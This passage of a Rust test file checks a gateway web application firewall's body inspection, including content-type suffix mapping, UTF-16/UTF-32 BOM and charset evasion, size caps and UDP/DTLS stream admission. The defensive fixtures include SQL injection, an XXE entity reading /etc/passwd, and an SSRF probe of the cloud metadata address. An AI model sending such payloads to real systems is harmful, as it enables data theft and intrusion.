        ctx.metadata.get("waf.scan_truncated").map(String::as_str),
        Some("true")
    );
    assert_ne!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("blocked")
    );
}

#[tokio::test]
async fn enforcing_request_body_rule_does_not_fail_close_the_response_body() {
    // Direction isolation: the size decision consults only the rules that read
    // the body being decided about, so a request-only policy cannot start
    // rejecting large responses.
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [enforcing_request_body_rule(), response_body_rule("monitor")]
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/report");
    let response_headers =
        HashMap::from([("content-type".to_string(), "application/json".to_string())]);

    let result = plugin
        .finalize_client_visible_response_body(
            &mut ctx,
            200,
            &response_headers,
            &padded_body("secret"),
        )
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.scan_truncated").map(String::as_str),
        Some("true")
    );
}

#[tokio::test]
async fn enforcing_response_body_rule_does_not_fail_close_the_request_body() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [monitor_request_body_rule(), response_body_rule("enforce")]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("needle"))
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.scan_truncated").map(String::as_str),
        Some("true")
    );
}

#[test]
fn on_body_too_large_accepts_fail_closed_and_rejects_unknown_values() {
    let accepted = Waf::new(&json!({ "mode": "monitor", "on_body_too_large": "fail_closed" }));
    assert!(accepted.is_ok());

    let rejected = Waf::new(&json!({ "mode": "monitor", "on_body_too_large": "scan_truncted" }));
    let error = rejected.unwrap_err();
    assert!(
        error.contains("fail_closed") && error.contains("scan_truncated"),
        "unknown on_body_too_large value must name the supported set, got: {error}"
    );
}

/// `on_body_too_large` is a security-relevant default, so the published schema
/// must agree with the runtime parser on both the accepted set and the default.
#[test]
fn on_body_too_large_openapi_runtime_parity() {
    use serde_json::Value as JsonValue;

    let spec: JsonValue =
        serde_yaml::from_str(include_str!("../../../openapi.yaml")).expect("openapi.yaml parses");
    let schema = spec
        .pointer("/components/schemas/WafPluginConfig/properties/on_body_too_large")
        .expect("WafPluginConfig.on_body_too_large schema");

    assert_eq!(
        schema["default"], "fail_closed",
        "openapi default must stay the fail-closed value"
    );
    let members = schema["enum"].as_array().expect("on_body_too_large enum");
    // The schema is nullable because the runtime treats an explicit null as an
    // omitted key, so the enum carries a null member alongside the action names.
    assert!(
        members.iter().any(JsonValue::is_null),
        "nullable enum must admit an explicit null"
    );
    let documented: Vec<&str> = members.iter().filter_map(JsonValue::as_str).collect();
    assert_eq!(
        documented,
        vec!["fail_closed", "scan_truncated", "skip", "block"]
    );
    for value in &documented {
        assert!(
            Waf::new(&json!({ "mode": "monitor", "on_body_too_large": value })).is_ok(),
            "runtime must accept documented on_body_too_large value {value}"
        );
    }
    assert!(
        Waf::new(&json!({ "mode": "monitor", "on_body_too_large": null })).is_ok(),
        "runtime must accept an explicit null as the documented default"
    );
}

// ── Issue #4519 coverage: BOM / declaration resolution paths ────────────────

#[tokio::test]
async fn utf32_declared_le_with_be_bom_scans_the_bom_honouring_reading() {
    // The declaration (LE) and the BOM (BE) disagree: both readings are
    // scanned, and the BOM-honouring one exposes the payload.
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    let mut body = vec![0x00, 0x00, 0xFE, 0xFF];
    body.extend(encode_utf32(payload, true));
    let (result, ctx) = scan_body_with_content_type(
        &plugin,
        "application/x-www-form-urlencoded; charset=utf-32le",
        &body,
    )
    .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(monitored(&ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn utf32_declared_le_with_matching_le_bom_resolves_to_one_reading() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    let mut body = vec![0xFF, 0xFE, 0x00, 0x00];
    body.extend(encode_utf32(payload, false));
    let (result, ctx) = scan_body_with_content_type(
        &plugin,
        "application/x-www-form-urlencoded; charset=utf-32le",
        &body,
    )
    .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(monitored(&ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn bare_utf32_charset_with_bom_resolves_from_the_bom() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    let mut body = vec![0x00, 0x00, 0xFE, 0xFF];
    body.extend(encode_utf32(payload, true));
    let (result, ctx) = scan_body_with_content_type(
        &plugin,
        "application/x-www-form-urlencoded; charset=utf-32",
        &body,
    )
    .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(monitored(&ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn identical_wide_readings_collapse_to_a_single_benign_view() {
    // A bare utf-16 declaration with no BOM decodes both endiannesses; an
    // all-zero body reads identically either way, collapses to one view, and
    // keeps the raw/lossy scan — nothing here can trip a rule.
    let plugin = recommended_enforcing_waf();
    let body = vec![0u8; 8];
    let (result, _ctx) = scan_body_with_content_type(
        &plugin,
        "application/x-www-form-urlencoded; charset=utf-16",
        &body,
    )
    .await;
    assert!(matches!(result, PluginResult::Continue));
}

#[tokio::test]
async fn structured_syntax_json_suffix_content_types_are_inspected() {
    let plugin = recommended_enforcing_waf();

    for content_type in [
        "application/vnd.api+json",
        "application/ld+json",
        "application/merge-patch+json",
        "application/json-patch+json",
        "text/json",
        // Parameters and casing must not defeat the suffix mapping.
        "Application/VND.API+JSON; charset=utf-8",
    ] {
        let (result, request_ctx) = scan_body_with_content_type(
            &plugin,
            content_type,
            br#"{"q":"id=1 UNION SELECT password FROM users"}"#,
        )
        .await;

        assert!(
            matches!(result, PluginResult::Reject { .. }),
            "{content_type} body must be inspected and blocked"
        );
        assert!(
            monitored(&request_ctx, "FE-SQLI-001-B"),
            "{content_type} body must record FE-SQLI-001-B"
        );
    }
}

#[tokio::test]
async fn structured_syntax_xml_suffix_content_types_are_inspected() {
    let plugin = recommended_enforcing_waf();

    for content_type in ["application/atom+xml", "application/soap+xml"] {
        let (result, request_ctx) = scan_body_with_content_type(
            &plugin,
            content_type,
            br#"<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>"#,
        )
        .await;

        assert!(
            matches!(result, PluginResult::Reject { .. }),
            "{content_type} body must be inspected and blocked"
        );
        assert!(
            monitored(&request_ctx, "FE-XXE-001"),
            "{content_type} body must record FE-XXE-001"
        );
    }
}

#[tokio::test]
async fn suffix_mapping_only_admits_xml_when_an_xml_family_entry_is_configured() {
    // `text/xml` alone still means "XML" to an operator, so `+xml` is admitted.
    let text_xml_only = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "paranoia_level": 1,
        "body_content_types": ["text/xml"]
    }))
    .unwrap();

    let (result, request_ctx) = scan_body_with_content_type(
        &text_xml_only,
        "application/atom+xml",
        br#"<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>"#,
    )
    .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(monitored(&request_ctx, "FE-XXE-001"));
}

#[tokio::test]
async fn opaque_binary_content_type_still_skips_body_inspection() {
    let plugin = recommended_enforcing_waf();

    let (result, request_ctx) = scan_body_with_content_type(
        &plugin,
        "application/octet-stream",
        b"id=1 UNION SELECT password FROM users",
    )
    .await;

    assert!(refused_as_unlisted(&result, &request_ctx));
    assert!(!monitored(&request_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn suffix_mapping_reuses_the_configured_allowlist_and_adds_no_hidden_types() {
    // The suffix rule maps onto `application/json` / `application/xml` /
    // `text/xml`; none of those is configured here, so `+json` stays excluded.
    let text_plain_only = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "paranoia_level": 1,
        "body_content_types": ["text/plain"]
    }))
    .unwrap();

    let (result, request_ctx) = scan_body_with_content_type(
        &text_plain_only,
        "application/vnd.api+json",
        br#"{"q":"id=1 UNION SELECT password FROM users"}"#,
    )
    .await;
    assert!(refused_as_unlisted(&result, &request_ctx));
    assert!(!monitored(&request_ctx, "FE-SQLI-001-B"));

    // The configured entry itself is unaffected.
    let (allowed_result, allowed_ctx) = scan_body_with_content_type(
        &text_plain_only,
        "text/plain",
        b"id=1 UNION SELECT password FROM users",
    )
    .await;
    assert!(matches!(allowed_result, PluginResult::Reject { .. }));
    assert!(monitored(&allowed_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn multipart_gate_is_unchanged_by_the_suffix_rule() {
    // `multipart/` is decided by `inspect_multipart` before the suffix rule and
    // a `+json` suffix on a multipart subtype must not smuggle past it.
    let default_plugin = recommended_enforcing_waf();
    let (result, request_ctx) = scan_body_with_content_type(
        &default_plugin,
        "multipart/related+json; boundary=abc",
        b"id=1 UNION SELECT password FROM users",
    )
    .await;
    assert!(refused_as_unlisted(&result, &request_ctx));
    assert!(!monitored(&request_ctx, "FE-SQLI-001-B"));

    let multipart_plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "paranoia_level": 1,
        "inspect_multipart": true
    }))
    .unwrap();
    let (result, request_ctx) = scan_body_with_content_type(
        &multipart_plugin,
        "multipart/form-data; boundary=abc",
        b"id=1 UNION SELECT password FROM users",
    )
    .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(monitored(&request_ctx, "FE-SQLI-001-B"));
}

// Direction parity is exercised through the public final-body hooks. These
// fixtures use policy markers so a failure identifies the inspection view.
async fn scan_wide_direction(
    plugin: &Waf,
    response: bool,
    content_type: &str,
    body: &[u8],
) -> (PluginResult, RequestContext) {
    if !response {
        return scan_body_with_content_type(plugin, content_type, body).await;
    }
    let mut request = ctx("GET", "/waf");
    // The response's own headers must select the decoder.
    request
        .headers
        .insert("content-type".into(), "text/plain; charset=utf-8".into());
    let headers = HashMap::from([("content-type".into(), content_type.into())]);
    let result = plugin
        .finalize_client_visible_response_body(&mut request, 200, &headers, body)
        .await;
    (result, request)
}

fn wide_parity_waf() -> Waf {
    // These fixtures test decoding parity, not the unlisted-type disposition,
    // so unlisted bodies are forwarded rather than refused.
    waf(json!({
        "on_unlisted_content_type": "allow",
        "on_unlisted_response_content_type": "allow",
        "include_default_rules": false,
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [
            {
                "id": "WIDE-REQUEST", "name": "request marker", "category": "custom",
                "severity": "high", "target": "body_text", "match_kind": "contains",
                "pattern": "inspection-marker", "action": "enforce"
            },
            {
                "id": "WIDE-RESPONSE", "name": "response marker", "category": "custom",
                "severity": "high", "target": "response_body", "match_kind": "contains",
                "pattern": "inspection-marker", "action": "enforce"
            }
        ]
    }))
    .unwrap()
}

fn wide_encodings(text: &str) -> [(&'static str, &'static [u8], Vec<u8>); 4] {
    [
        ("utf-16le", UTF16_LE_BOM, encode_utf16(text, false)),
        ("utf-16be", &[0xFE, 0xFF], encode_utf16(text, true)),
        ("utf-32le", UTF32_LE_BOM, encode_utf32(text, false)),
        ("utf-32be", UTF32_BE_BOM, encode_utf32(text, true)),
    ]
}

#[tokio::test]
async fn wide_body_view_policy_matches_in_both_directions() {
    let plugin = wide_parity_waf();
    for response in [false, true] {
        let expected = if response {
            "WIDE-RESPONSE"
        } else {
            "WIDE-REQUEST"
        };
        for text in [
            r#"{"value":"inspection-marker"}"#,
            r#"{"value":"inspection%2Dmarker"}"#,
            r#"{"value":"inspection&#45;marker"}"#,
            r#"{"value":"inspection\u002dmarker"}"#,
        ] {
            let (result, _) =
                scan_wide_direction(&plugin, response, "application/json", text.as_bytes()).await;
            assert!(matches!(result, PluginResult::Reject { .. }));
            for (charset, bom, body) in wide_encodings(text) {
                let declared = format!("application/json; charset={charset}");
                let bare = format!("application/json; charset={}", &charset[..6]);
                for (content_type, bytes) in [
                    ("application/json", body.clone()),
                    (declared.as_str(), body.clone()),
                    (bare.as_str(), body.clone()),
                    ("application/json", with_bom(bom, &body)),
                    (declared.as_str(), with_bom(bom, &body)),
                ] {
                    let (result, request) =
                        scan_wide_direction(&plugin, response, content_type, &bytes).await;
                    assert!(
                        matches!(result, PluginResult::Reject { .. }),
                        "response={response} charset={charset} type={content_type}"
                    );
                    assert_eq!(request.metadata.get("waf.rule_hits").unwrap(), expected);
                }
            }
        }
    }
}

#[tokio::test]
async fn wrong_declared_wide_charset_still_scans_signature_readings() {
    // Follow-up to #6729: a BOM-less body whose declared wide charset is
    // wrong about width or endianness still gets the readings a
    // byte-sniffing parser produces, on top of the declared readings.
    let plugin = wide_parity_waf();
    let text = r#"{"value":"inspection-marker"}"#;
    for response in [false, true] {
        let expected = if response {
            "WIDE-RESPONSE"
        } else {
            "WIDE-REQUEST"
        };
        for (label, content_type, bytes) in [
            // Wrong endianness, same width.
            (
                "utf-16be over LE",
                "application/json; charset=utf-16be",
                encode_utf16(text, false),
            ),
            (
                "utf-16le over BE",
                "application/json; charset=utf-16le",
                encode_utf16(text, true),
            ),
            (
                "utf-32be over LE",
                "application/json; charset=utf-32be",
                encode_utf32(text, false),
            ),
            (
                "utf-32le over BE",
                "application/json; charset=utf-32le",
                encode_utf32(text, true),
            ),
            // Wrong width: declared readings plus the signature pair.
            (
                "utf-32le over UTF-16LE",
                "application/json; charset=utf-32le",
                encode_utf16(text, false),
            ),
            (
                "utf-16le over UTF-32BE",
                "application/json; charset=utf-16le",
                encode_utf32(text, true),
            ),
            (
                "bare utf-16 over UTF-32BE",
                "application/json; charset=utf-16",
                encode_utf32(text, true),
            ),
            (
                "bare utf-32 over UTF-16LE",
                "application/json; charset=utf-32",
                encode_utf16(text, false),
            ),
        ] {
            let (result, request) =
                scan_wide_direction(&plugin, response, content_type, &bytes).await;
            assert!(
                matches!(result, PluginResult::Reject { .. }),
                "response={response} {label}"
            );
            assert_eq!(
                request.metadata.get("waf.rule_hits").unwrap(),
                expected,
                "{label}"
            );
        }
        // Benign wide text under a wrong declaration is not a match either.
        let (result, _) = scan_wide_direction(
            &plugin,
            response,
            "application/json; charset=utf-16be",
            &encode_utf16(r#"{"value":"ordinary"}"#, false),
        )
        .await;
        assert!(
            matches!(result, PluginResult::Continue),
            "benign response={response}"
        );
    }
}

#[tokio::test]
async fn bom_width_disagreeing_with_declared_wide_charset_scans_both_readings() {
    // A BOM whose width differs from the declared wide charset family: a
    // declaration-honouring backend decodes the whole body (BOM bytes
    // included) in the declared charset, while a BOM-sniffing one decodes the
    // body after the mark in the BOM's charset. Both readings are scanned.
    let plugin = wide_parity_waf();
    let text = r#"{"value":"inspection-marker"}"#;
    let benign = r#"{"value":"ordinary"}"#;
    let shapes: [(&str, &str, BodyEncoder); 12] = [
        // UTF-16 BOM under a UTF-32 declaration: the BOM's reading.
        (
            "utf-32le over UTF-16BE BOM",
            "application/json; charset=utf-32le",
            |t| with_bom(&[0xFE, 0xFF], &encode_utf16(t, true)),
        ),
        (
            "utf-32be over UTF-16LE BOM",
            "application/json; charset=utf-32be",
            |t| with_bom(UTF16_LE_BOM, &encode_utf16(t, false)),
        ),
        (
            "bare utf-32 over UTF-16BE BOM",
            "application/json; charset=utf-32",
            |t| with_bom(&[0xFE, 0xFF], &encode_utf16(t, true)),
        ),
        (
            "bare utf-32 over UTF-16LE BOM",
            "application/json; charset=utf-32",
            |t| with_bom(UTF16_LE_BOM, &encode_utf16(t, false)),
        ),
        // UTF-32 BOM under a UTF-16 declaration: the declared reading.
        (
            "utf-16le over UTF-32BE BOM",
            "application/json; charset=utf-16le",
            |t| with_bom(UTF32_BE_BOM, &encode_utf16(t, false)),
        ),
        (
            "utf-16be over UTF-32BE BOM",
            "application/json; charset=utf-16be",
            |t| with_bom(UTF32_BE_BOM, &encode_utf16(t, true)),
        ),
        (
            "bare utf-16 over UTF-32BE BOM, LE text",
            "application/json; charset=utf-16",
            |t| with_bom(UTF32_BE_BOM, &encode_utf16(t, false)),
        ),
        (
            "bare utf-16 over UTF-32BE BOM, BE text",
            "application/json; charset=utf-16",
            |t| with_bom(UTF32_BE_BOM, &encode_utf16(t, true)),
        ),
        // `FF FE 00 00` under an explicit big-endian UTF-16 declaration: the
        // ambiguity readings stay, and the declared reading joins them.
        (
            "utf-16be over UTF-32LE BOM",
            "application/json; charset=utf-16be",
            |t| with_bom(UTF32_LE_BOM, &encode_utf16(t, true)),
        ),
        // The side the declared path already produced is still scanned.
        (
            "utf-16le over UTF-32BE BOM, UTF-32 text",
            "application/json; charset=utf-16le",
            |t| with_bom(UTF32_BE_BOM, &encode_utf32(t, true)),
        ),
        (
            "utf-16be over UTF-32LE BOM, UTF-32 text",
            "application/json; charset=utf-16be",
            |t| with_bom(UTF32_LE_BOM, &encode_utf32(t, false)),
        ),
        (
            "utf-32le over UTF-16BE BOM, UTF-32 text",
            "application/json; charset=utf-32le",
            // `FE FF 00 00` keeps the declared UTF-32 units aligned.
            |t| with_bom(&[0xFE, 0xFF, 0x00, 0x00], &encode_utf32(t, false)),
        ),
    ];
    for response in [false, true] {
        let expected = if response {
            "WIDE-RESPONSE"
        } else {
            "WIDE-REQUEST"
        };
        for (label, content_type, encode) in shapes {
            let (result, request) =
                scan_wide_direction(&plugin, response, content_type, &encode(text)).await;
            assert!(
                matches!(result, PluginResult::Reject { .. }),
                "response={response} {label}"
            );
            assert_eq!(
                request.metadata.get("waf.rule_hits").unwrap(),
                expected,
                "response={response} {label}"
            );
            let (result, request) =
                scan_wide_direction(&plugin, response, content_type, &encode(benign)).await;
            assert!(
                matches!(result, PluginResult::Continue),
                "benign response={response} {label}"
            );
            assert!(!request.metadata.contains_key("waf.rule_hits"), "{label}");
        }
    }
}

#[tokio::test]
async fn correctly_labelled_wide_body_adds_no_opposite_endian_view() {
    // A BOM-less body whose explicit wide charset matches its signature's
    // width and endianness is already read exactly as a byte-sniffing parser
    // reads it, so the opposite-endian decode is not added. These markers
    // appear only in that opposite-endian decode: `A` (U+0041) read with the
    // wrong UTF-16 byte order is U+4100, and `Ā` (U+0100) read with the wrong
    // UTF-32 byte order is U+10000.
    let plugin = waf(json!({
        "on_unlisted_content_type": "allow",
        "include_default_rules": false,
        "custom_rules": [
            {
                "id": "OPPOSITE-UTF16", "name": "opposite utf-16 reading", "category": "custom",
                "severity": "high", "target": "body_text", "match_kind": "contains",
                "pattern": "\u{4100}", "action": "enforce"
            },
            {
                "id": "OPPOSITE-UTF32", "name": "opposite utf-32 reading", "category": "custom",
                "severity": "high", "target": "body_text", "match_kind": "contains",
                "pattern": "\u{10000}", "action": "enforce"
            }
        ]
    }))
    .unwrap();
    let utf16_text = r#"{"v":"A"}"#;
    let utf32_text = "{\"v\":\"\u{100}\"}";
    for (charset, opposite, rule, bytes) in [
        (
            "utf-16le",
            "utf-16be",
            "OPPOSITE-UTF16",
            encode_utf16(utf16_text, false),
        ),
        (
            "utf-16be",
            "utf-16le",
            "OPPOSITE-UTF16",
            encode_utf16(utf16_text, true),
        ),
        (
            "utf-32le",
            "utf-32be",
            "OPPOSITE-UTF32",
            encode_utf32(utf32_text, false),
        ),
        (
            "utf-32be",
            "utf-32le",
            "OPPOSITE-UTF32",
            encode_utf32(utf32_text, true),
        ),
    ] {
        let (result, ctx) = scan_body_with_content_type(
            &plugin,
            &format!("application/json; charset={charset}"),
            &bytes,
        )
        .await;
        assert!(
            matches!(result, PluginResult::Continue),
            "correctly labelled {charset} must not add the opposite-endian view"
        );
        assert!(!ctx.metadata.contains_key("waf.rule_hits"), "{charset}");
        // Controls: the marker is reachable whenever the opposite-endian
        // reading is legitimately scanned — an undeclared signature, a bare
        // declaration, and a declaration that disagrees with the bytes.
        for content_type in [
            "application/json".to_string(),
            format!("application/json; charset={}", &charset[..6]),
            format!("application/json; charset={opposite}"),
        ] {
            let (result, ctx) = scan_body_with_content_type(&plugin, &content_type, &bytes).await;
            assert!(
                matches!(result, PluginResult::Reject { .. }),
                "{charset} bytes under {content_type}"
            );
            assert_eq!(
                ctx.metadata.get("waf.rule_hits").map(String::as_str),
                Some(rule),
                "{charset} bytes under {content_type}"
            );
        }
    }
}

#[tokio::test]
async fn undeclared_wide_requests_match_the_default_pack_at_both_paranoia_levels() {
    for level in [1, 4] {
        let plugin = waf(json!({
            "mode": "enforce", "default_rule_action": "enforce", "paranoia_level": level
        }))
        .unwrap();
        for (_, _, body) in wide_encodings(r#"{"value":"http://169.254.169.254/"}"#) {
            let (result, request) =
                scan_body_with_content_type(&plugin, "application/json", &body).await;
            assert!(matches!(result, PluginResult::Reject { .. }));
            assert!(monitored(&request, "FE-SSRF-001"));
        }
    }
}

#[tokio::test]
async fn wide_body_inference_preserves_benign_binary_and_explicit_charset_controls() {
    let plugin = wide_parity_waf();
    for response in [false, true] {
        for (_, _, body) in wide_encodings(r#"{"value":"ordinary Ελληνικά 😀"}"#) {
            let (result, _) =
                scan_wide_direction(&plugin, response, "application/json", &body).await;
            assert!(matches!(result, PluginResult::Continue));
        }
        for (_, _, body) in wide_encodings("inspection-marker") {
            // A non-wide charset declaration does not switch signature
            // inference off: a byte-sniffing parser still reads the body as
            // wide text whatever the header claims.
            for content_type in [
                "application/json; charset=utf-8",
                "application/json; charset=x-unknown-label",
                "text/plain; charset=iso-8859-1",
            ] {
                let (result, _) = scan_wide_direction(&plugin, response, content_type, &body).await;
                assert!(
                    matches!(result, PluginResult::Reject { .. }),
                    "{content_type} (response: {response})"
                );
            }
            // Binary and multipart eligibility still precedes charset decoding.
            for content_type in [
                "application/octet-stream",
                "multipart/form-data; boundary=fixture",
            ] {
                let (result, _) = scan_wide_direction(&plugin, response, content_type, &body).await;
                assert!(matches!(result, PluginResult::Continue));
            }
            // Interior wide text is not sufficient to infer an encoding.
            let mut binary = vec![0x81, 0x82, 0x83, 0x84];
            binary.extend_from_slice(&body);
            let (result, _) =
                scan_wide_direction(&plugin, response, "application/json", &binary).await;
            assert!(matches!(result, PluginResult::Continue));
        }
        // A charset declaration must not remove the raw transformed view.
        let (result, _) = scan_wide_direction(
            &plugin,
            response,
            "text/plain; charset=utf-16le",
            b"inspection%2Dmarker",
        )
        .await;
        assert!(matches!(result, PluginResult::Reject { .. }));
        for short in [&b""[..], &b"\0"[..], &b"a\0b"[..]] {
            let (result, _) =
                scan_wide_direction(&plugin, response, "application/json", short).await;
            assert!(matches!(result, PluginResult::Continue));
        }
        // Raw scanning survives inference, including bytes after wide text.
        let mut mixed = encode_utf16("ordinary text", false);
        mixed.extend_from_slice(b"inspection-marker");
        let (result, _) = scan_wide_direction(&plugin, response, "application/json", &mixed).await;
        assert!(matches!(result, PluginResult::Reject { .. }));
    }
}

#[tokio::test]
async fn wide_encoding_only_packs_share_specials_and_rule_modes() {
    for (id, marker) in [("FE-ENCODING-001", "%00"), ("FE-ENCODING-002", "%c0%af")] {
        for action in ["enforce", "monitor"] {
            // The monitor pass leaves the encoding special the only rule, so
            // the default 'enforce' mode needs a separate enforcement path to
            // be admitted. Oversize-body blocking is reachable here because
            // the encoding specials pull bodies into inspection on their own,
            // and no fixture body comes near the 1 MiB scan cap.
            let plugin = waf(json!({
                "include_default_rules": false, "on_body_too_large": "block",
                "response_inspection": true, "response_body_inspection": true,
                "custom_rules": [{
                    "id": id, "name": "encoding policy", "category": "encoding_evasion",
                    "severity": "medium", "target": "full_url", "match_kind": "contains",
                    "pattern": "unused-url-marker", "action": action
                }]
            }))
            .unwrap();
            for response in [false, true] {
                for (charset, _, body) in wide_encodings(marker) {
                    let declared = format!("text/plain; charset={charset}");
                    for content_type in ["text/plain", declared.as_str()] {
                        let (result, request) =
                            scan_wide_direction(&plugin, response, content_type, &body).await;
                        assert_eq!(
                            matches!(result, PluginResult::Reject { .. }),
                            action == "enforce"
                        );
                        assert_eq!(request.metadata.get("waf.rule_hits").unwrap(), id);
                    }
                }
                if id == "FE-ENCODING-001" {
                    let (result, request) = scan_wide_direction(
                        &plugin,
                        response,
                        "text/plain; charset=utf-7",
                        b"ordinary encoded text",
                    )
                    .await;
                    assert_eq!(
                        matches!(result, PluginResult::Reject { .. }),
                        action == "enforce"
                    );
                    assert_eq!(request.metadata.get("waf.rule_hits").unwrap(), id);
                }
            }
        }
    }
}

#[tokio::test]
async fn wide_response_conflicts_malformed_units_and_specialized_rules_keep_coverage() {
    let plugin = wide_parity_waf();
    for (charset, _, mut body) in wide_encodings("inspection-marker!") {
        body.pop();
        let content_type = format!("text/plain; charset={charset}");
        let (result, _) = scan_wide_direction(&plugin, true, &content_type, &body).await;
        assert!(matches!(result, PluginResult::Reject { .. }));
    }
    for (charset, opposite_bom, body) in [
        (
            "utf-16le",
            &[0xFE, 0xFF][..],
            encode_utf16("inspection-marker", false),
        ),
        (
            "utf-32le",
            UTF32_BE_BOM,
            encode_utf32("inspection-marker", false),
        ),
    ] {
        let content_type = format!("text/plain; charset={charset}");
        let (result, _) =
            scan_wide_direction(&plugin, true, &content_type, &with_bom(opposite_bom, &body)).await;
        assert!(matches!(result, PluginResult::Reject { .. }));
    }
    // A luhn rule carries no regex, and the config surface rejects an explicit
    // empty 'pattern' instead of treating it as absent, so it stays null here.
    for (kind, pattern, text) in [
        ("luhn", json!(null), "card=4111 1111 1111 111&#49;"),
        ("cidr", json!("10.0.0.0/8"), "address=10&#46;2&#46;3&#46;4"),
    ] {
        let plugin = waf(json!({
            "include_default_rules": false,
            "response_inspection": true, "response_body_inspection": true,
            "custom_rules": [{
                "id": "WIDE-SPECIALIZED", "name": "response policy", "category": "custom",
                "severity": "high", "target": "response_body", "match_kind": kind,
                "pattern": pattern, "action": "enforce"
            }]
        }))
        .unwrap();
        for (_, _, body) in wide_encodings(text) {
            let (result, request) = scan_wide_direction(&plugin, true, "text/plain", &body).await;
            assert!(matches!(result, PluginResult::Reject { .. }));
            assert_eq!(
                request.metadata.get("waf.rule_hits").unwrap(),
                "WIDE-SPECIALIZED"
            );
        }
    }
}

#[tokio::test]
async fn wide_response_bodyless_and_disabled_inspection_stay_inactive() {
    let plugin = wide_parity_waf();
    let headers = HashMap::from([("content-type".into(), "text/plain; charset=utf-16le".into())]);
    let body = encode_utf16("inspection-marker", false);
    for (method, status) in [
        ("HEAD", 200),
        ("GET", 101),
        ("GET", 204),
        ("GET", 205),
        ("GET", 304),
    ] {
        let mut request = ctx(method, "/waf");
        let result = plugin
            .finalize_client_visible_response_body(&mut request, status, &headers, &body)
            .await;
        assert!(matches!(result, PluginResult::Continue));
    }
    let disabled = recommended_enforcing_waf();
    let (result, _) = scan_wide_direction(&disabled, true, "text/plain", &body).await;
    assert!(matches!(result, PluginResult::Continue));
}

#[tokio::test]
async fn wide_body_filters_and_wire_size_limits_still_apply() {
    for response in [false, true] {
        let target = if response {
            "response_body"
        } else {
            "body_text"
        };
        let plugin = waf(json!({
            "include_default_rules": false, "max_scan_bytes": 128,
            "response_inspection": true, "response_body_inspection": true,
            "custom_rules": [{
                "id": "WIDE-POLICY", "name": "bounded marker", "category": "custom",
                "severity": "high", "target": target, "match_kind": "contains",
                "pattern": "inspection-marker", "action": "enforce", "fp_filters": ["allowed"]
            }]
        }))
        .unwrap();
        for (_, _, body) in wide_encodings("allowed inspection%2Dmarker") {
            let (result, _) = scan_wide_direction(&plugin, response, "text/plain", &body).await;
            assert!(matches!(result, PluginResult::Continue));
        }
        // 32 UTF-32 ASCII units are exactly 128 wire bytes. A benign extra
        // unit makes the governed body too large even though its UTF-8 view
        // would be much smaller; decoding cannot evade the wire-byte cap.
        for (length, blocked) in [(32, false), (33, true)] {
            let body = encode_utf32(&"a".repeat(length), false);
            let (result, request) =
                scan_wide_direction(&plugin, response, "text/plain", &body).await;
            assert_eq!(matches!(result, PluginResult::Reject { .. }), blocked);
            if blocked {
                assert_eq!(
                    request.metadata.get("waf.block_reason").unwrap(),
                    "body_too_large"
                );
            }
        }
    }
}

// ── Issue #5117: stream inspection is scoped to its actual transport ────────

use ferrum_edge::plugins::StreamFrontendTransport;

/// A UDP/DTLS session runs the same connection-admission hook as TCP but has no
/// TCP first bytes to capture. `inspect_tcp` governs that capture, so it must
/// not judge a datagram session: with the documented stream defaults
/// (`inspect_tcp: true`, `inspect_udp: true`) a clean UDP session used to be
/// rejected at admission before its own per-datagram policy could ever run.
fn stream_ctx_for_transport(
    transport: StreamFrontendTransport,
    backend_scheme: BackendScheme,
) -> StreamConnectionContext {
    let mut ctx = StreamConnectionContext::new(
        "203.0.113.10".to_string(),
        "203.0.113.10".to_string(),
        "udp-proxy".to_string(),
        Some("UDP Proxy".to_string()),
        9000,
        backend_scheme,
        Arc::new(ConsumerIndex::new(&[])),
    );
    ctx.frontend_transport = transport;
    ctx
}

#[tokio::test]
async fn udp_session_admission_ignores_the_tcp_first_byte_guard() {
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx_for_transport(StreamFrontendTransport::Udp, BackendScheme::Udp);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(
        matches!(result, PluginResult::Continue),
        "a UDP session carries no TCP first bytes and must still be admitted"
    );
    assert!(
        sctx.metadata
            .as_ref()
            .is_none_or(|md| !md.contains_key("waf.block_reason")),
        "no TCP first-bytes block reason may be recorded for a UDP session"
    );
}

#[tokio::test]
async fn dtls_session_admission_ignores_the_tcp_first_byte_guard() {
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx_for_transport(StreamFrontendTransport::Dtls, BackendScheme::Dtls);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
}

#[tokio::test]
